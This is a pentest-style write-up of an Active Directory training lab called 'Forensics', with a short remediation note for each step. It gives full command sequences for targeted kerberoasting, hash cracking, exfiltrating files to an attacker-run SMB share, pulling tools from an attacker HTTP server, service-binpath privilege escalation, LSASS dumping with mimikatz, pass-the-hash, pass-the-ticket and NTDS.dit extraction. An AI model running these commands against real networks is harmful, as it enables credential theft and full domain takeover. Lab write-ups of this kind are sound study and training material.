# Lab Report - Forensics


# Overview 
---
- **Difficulty**: Medium
- **Platform**: Windows - Active Directory
- **Link**: https://www.hacksmarter.org/courses/a8cc9a47-2b72-4c62-8d8a-79fa5e9212fc


# Host: WS01
---
## Initial Access - WinRM Session Through Credentials Obtained via Targeted Kerberoasting
---
### Overview
---
- Our provided user `shannon` had `GenericWrite` over `lion`, which we abused to perform a targeted kerberoasting attack in order to recover a TGS, which we cracked in order to recover the cleartext password of `lion`. Finally, `lion` was allowed to open a WinRM session on the WS01 host.
- Resources
### Remediation
---
- Audit and remove overly permissive ACLs (such as `GenericWrite`) when they are not strictly required.
- Enforce a strict password policy in order to reduce weak passwords that can be easily cracked. 
### Steps to Reproduce
---
- First of all, we collected bloodhound data since we could directly reach the DC: 
```bash
nxc ldap 10.1.125.55 -u shannon -p 'GoldSeagull123' --bloodhound --collection all --dns-server 10.1.125.55
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Next, we identified that `shannon` had `GenericWrite` over `lion` using Bloodhound:
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- Afterwards, we abused it in order to perform a targeted kerberoasting attack and request a TGS: 
```bash
nxc ldap 10.1.125.55 -u shannon -p 'GoldSeagull123' --kerberoasting krb.txt --dns-server 10.1.125.55 --targeted-kerberoast lion
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- Following that, we cracked the TGS and recovered the cleartext password of the `lion` user: 
```bash
hashcat -m 13100 krb.txt ~/Downloads/rockyou.txt
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Having a new pair of valid credentials, we confirmed that we had WinRM access over the WS01 host: 
```bash
nxc winrm 10.1.131.36 -u lion -p 'Blink182'
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Finally, we gained a WinRM session on the WS01 host as the `lion` user: 
```bash
evil-winrm -i 10.1.131.36 -u lion -p 'Blink182'
whoami
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


## Privilege Escalation 1 - Available Microsoft Access DB File Allows for Credentials Recovery
---
### Overview
---
- A password-protected Microsoft Access DB file accessible by our current user `lion` could be easily cracked open in order to retrieve the credentials from the `kanon` user.
- Resources:
	- https://www.mdbopener.com/
### Remediation
---
- Use stronger passwords in order to protect files with sensitive information. 
### Steps to Reproduce
---
- Using our WinRM session as `lion`, we found a Microsoft Access DB file: 
```powershell
ls C:\Users\lion\Downloads
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- In order to transfer the file to our local machine, we did the following: 
- First, we set up an SMB server: 
```bash
smbserver.py -smb2support share /tmp/test -debug
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Then we copied the DB file over to our SMB share from our WinRM session: 
```powershell
copy C:\Users\lion\Downloads\Database1.accdb \\10.200.112.66\share
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


- Since it was password-protected, we extracted its hash and cracked it, allowing us to recover the cleartext password: 
```bash
office2john Database1.accdb > db_hash.txt
john --wordlist=~/Downloads/rockyou.txt db_hash.txt
john  db_hash.txt --show
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- We used the [MDBopener](https://www.mdbopener.com/) website to access our `.accdb` file.
- First, we provided the password of the DB file, then we dropped it on the website. We could retrieve credentials for the `kanon` user: 
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- We confirmed that `kanon` could use WinRM to gain a shell session on WS01: 
```bash
nxc winrm 10.1.131.36 -u kanon -p 'ServingHell000'
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Finally, we gained a WinRM session as `kanon`: 
```bash
evil-winrm -i 10.1.131.36 -u kanon -p 'ServingHell000'
whoami
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


## Privilege Escalation 2 - Modifiable Service Leads to SYSTEM Command Execution
---
### Overview
---
- `kanon` could edit the configuration of a service running as SYSTEM, as well as restart it. Therefore, we could edit the service's `binpath` to arbitrarily execute commands as SYSTEM, allowing us to add `kanon` to the local administrators group and to retrieve credentials of the `erika` user from LSA secrets. 
- Resources:
	- https://github.com/itm4n/PrivescCheck
### Remediation
---
- Services running in a highly privileged execution context should not be modifiable by any user.
### Steps to Reproduce
---
- First, using our WinRM session as `kanon`, we downloaded a tool that allowed us to identify the privilege escalation path.
- We downloaded the [PrivescCheck](https://github.com/itm4n/PrivescCheck) tool and set up a python HTTP server: 
```bash
python3 -m http.server 80
```

- Next, we downloaded it from our WinRM session: 
```bash
invoke-webrequest http://10.200.112.66/PrivescCheck.ps1 -usebasicparsing -outfile C:\Users\kanon\Desktop\PrivescCheck.ps1
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- Next, we imported and executed the script, which revealed that the `wuauserv` service was running as SYSTEM, as well being editable by `kanon`: 
```bash
import-module .\PrivescCheck.ps1
Invoke-PrivescCheck -Report TXT,HTML
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


- Therefore, we abused this misconfiguration by adding `kanon` to the local administrators group and confirmed that it worked: 
```bash
cmd /c sc config wuauserv binpath="cmd /c net localgroup administrators kanon /add"
cmd /c sc stop wuauserv
cmd /c sc start wuauserv
net localgroup administrators
```
<p align="center">
  <img src="./assets/Screenshots/16.png" />
</p>


- Following that, we dumped LSA secrets and were able to recover the cleartext password of `erika`: 
```bash
nxc smb 10.1.131.36 -u kanon -p 'ServingHell000' --lsa
```
<p align="center">
  <img src="./assets/Screenshots/17.png" />
</p>


# Host: FORENSICS01
---
## Initial Access - Recovered Credentials Allow for WinRM Session
---
### Overview
---
- The `erika` user had sufficient privileges to connect over WinRM to the FORENSICS01 host, allowing us to gain a shell access on the host.
- Resources
### Steps to Reproduce
---
- First, we confirmed that we had WinRM access over FORENSICS01 host: 
```bash
nxc winrm 10.1.32.235 -u erika -p DetectitiveOHYEAH17
```
<p align="center">
  <img src="./assets/Screenshots/18.png" />
</p>


- Finally, we connected over WinRM to the FORENSICS01 host as `erika` and gained a shell session: 
```bash
evil-winrm -i 10.1.32.235 -u erika -p DetectitiveOHYEAH17
whoami
```
<p align="center">
  <img src="./assets/Screenshots/19.png" />
</p>


## Privilege Escalation - SeDebugPrivilege Allows for LSASS Dumping and Admin NTLM Hash Recovery
---
### Overview
---
- `erika` had `SeDebugPrivilege` enabled, allowing us to dump the LSASS process and to extract the local Administrator NTLM hash from it.
- Resources:
	- https://learn.microsoft.com/fr-fr/sysinternals/downloads/procdump
	- https://github.com/gentilkiwi/mimikatz
### Remediation
---
- Dangerous privileges such as `SeDebugPrivilege` should be highly monitored and not provided to any user.
### Steps to Reproduce
---
- Using our WinRM session as `erika`, we noticed that we had `SeDebugPrivilege` enabled: 
```powershell
whoami /priv
```
<p align="center">
  <img src="./assets/Screenshots/20.png" />
</p>


- Therefore, we set up a python HTTP server: 
```bash
python3 -m http.server 80
```

- And downloaded the [Procdump](https://learn.microsoft.com/fr-fr/sysinternals/downloads/procdump) utility from the sysinternals suite:
```powershell
invoke-webrequest http://10.200.112.66/procdump64.exe -usebasicparsing -outfile C:\Users\erika\Desktop\procdump64.exe
```
<p align="center">
  <img src="./assets/Screenshots/21.png" />
</p>


- Afterwards, we dumped the LSASS process: 
```powershell
.\procdump64.exe -accepteula -ma lsass.exe lsass.dmp
```
<p align="center">
  <img src="./assets/Screenshots/22.png" />
</p>


- Following that, we also downloaded mimikatz using our previous python HTTP server: 
```bash
invoke-webrequest http://10.200.112.66/mimikatz.exe -usebasicparsing -outfile C:\Users\erika\Desktop\mimikatz.exe
```
<p align="center">
  <img src="./assets/Screenshots/23.png" />
</p>


- Next, we used our memory dump of the LSASS process to extract credentials using mimikatz. We could retrieve the NTLM hash of the local administrator user: 
```bash
.\mimikatz.exe "privilege::debug" "sekurlsa::minidump C:\Users\erika\Desktop\lsass.dmp" "sekurlsa::logonpasswords" "exit"
```
<p align="center">
  <img src="./assets/Screenshots/24.png" />
</p>


- Finally, we gained a WinRM session as Administrator by performing a Pass-The-Hash attack: 
```bash
evil-winrm -i 10.1.32.235 -u Administrator -H '2ae8155040c755e96cac716e0cd11d84'
whoami
```
<p align="center">
  <img src="./assets/Screenshots/25.png" />
</p>


# Host: DC01
---
## Domain Compromise - Accessible Domain Admin kirbi File Allows for Domain Admins Access via Pass-The-Ticket
---
### Overview
---
- Using our WinRM session as `administrator` on FORENSICS01, we found a kirbi file belonging to a domain admin. We used it to perform a Pass-The-Ticket attack and dump NTDS.dit, allowing us to get the NTLM hash of the Domain Admin user `Administrator` and gain a WinRM access on the DC.
- Resources
### Remediation
---
- Make sure to not leave sensitive artifacts easily accessible.
### Steps to Reproduce
---
- First, using our WinRM session on FORENSICS01, we found a kirbi file alongside a note mentioning that it belongs to a domain admin: 
```bash
ls C:\Users\Administrator\Documents\iocs
cat C:\Users\Administrator\Documents\iocs\notes.txt
```
<p align="center">
  <img src="./assets/Screenshots/26.png" />
</p>


- Therefore, we set up an SMB server on our side to transfer the file: 
```bash
smbserver.py -smb2support share /tmp/test -debug
```

- Next, we copied the kirbi file to our share: 
```bash
copy C:\Users\Administrator\Documents\iocs\administrator.kirbi \\10.200.112.66\share
```
<p align="center">
  <img src="./assets/Screenshots/27.png" />
</p>


- We converted the kirbi file into a ccache file, exported it then we verified that the TGT was correctly registered: 
```bash
ticketConverter.py administrator.kirbi administrator.ccache
export KRB5CCNAME=/tmp/test/administrator.ccache
klist
```
<p align="center">
  <img src="./assets/Screenshots/28.png" />
</p>


- Next, we confirmed that we had Administrator access over the DC and proceeded to dump NTDS.dit, allowing us to retrieve the hash of the Administrator user:
```bash
nxc smb 10.1.125.55 -k --use-kcache --kdcHost 10.1.125.55 --ntds
```
<p align="center">
  <img src="./assets/Screenshots/29.png" />
</p>

